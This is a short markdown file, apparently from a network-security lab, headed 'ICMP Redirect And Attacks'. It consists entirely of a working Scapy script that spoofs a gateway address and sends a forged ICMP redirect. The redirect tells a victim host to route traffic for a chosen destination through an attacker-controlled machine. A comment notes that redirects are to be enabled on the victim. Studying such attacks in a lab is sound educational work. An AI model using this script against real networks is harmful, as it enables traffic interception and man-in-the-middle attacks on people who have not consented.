# ICMP Redirect And Attacks

## Attack Code

#!/usr/bin/python3

from scapy.all import *

# Remember to run the following command on victim
# sudo sysctl net.ipv4.conf.all.accept_redirects=1

ip = IP(src="10.0.2.1", dst="10.0.2.7")
icmp = ICMP(type=5, code=1)  # Code 1 means redirect
icmp.gw = "10.0.2.6"  # to use 10.0.2.6 as gateway

ip2 = IP(src="10.0.2.7", dst="1.2.3.4")
send(ip / icmp / ip2 / UDP())  # ip2/UDP() is a payload
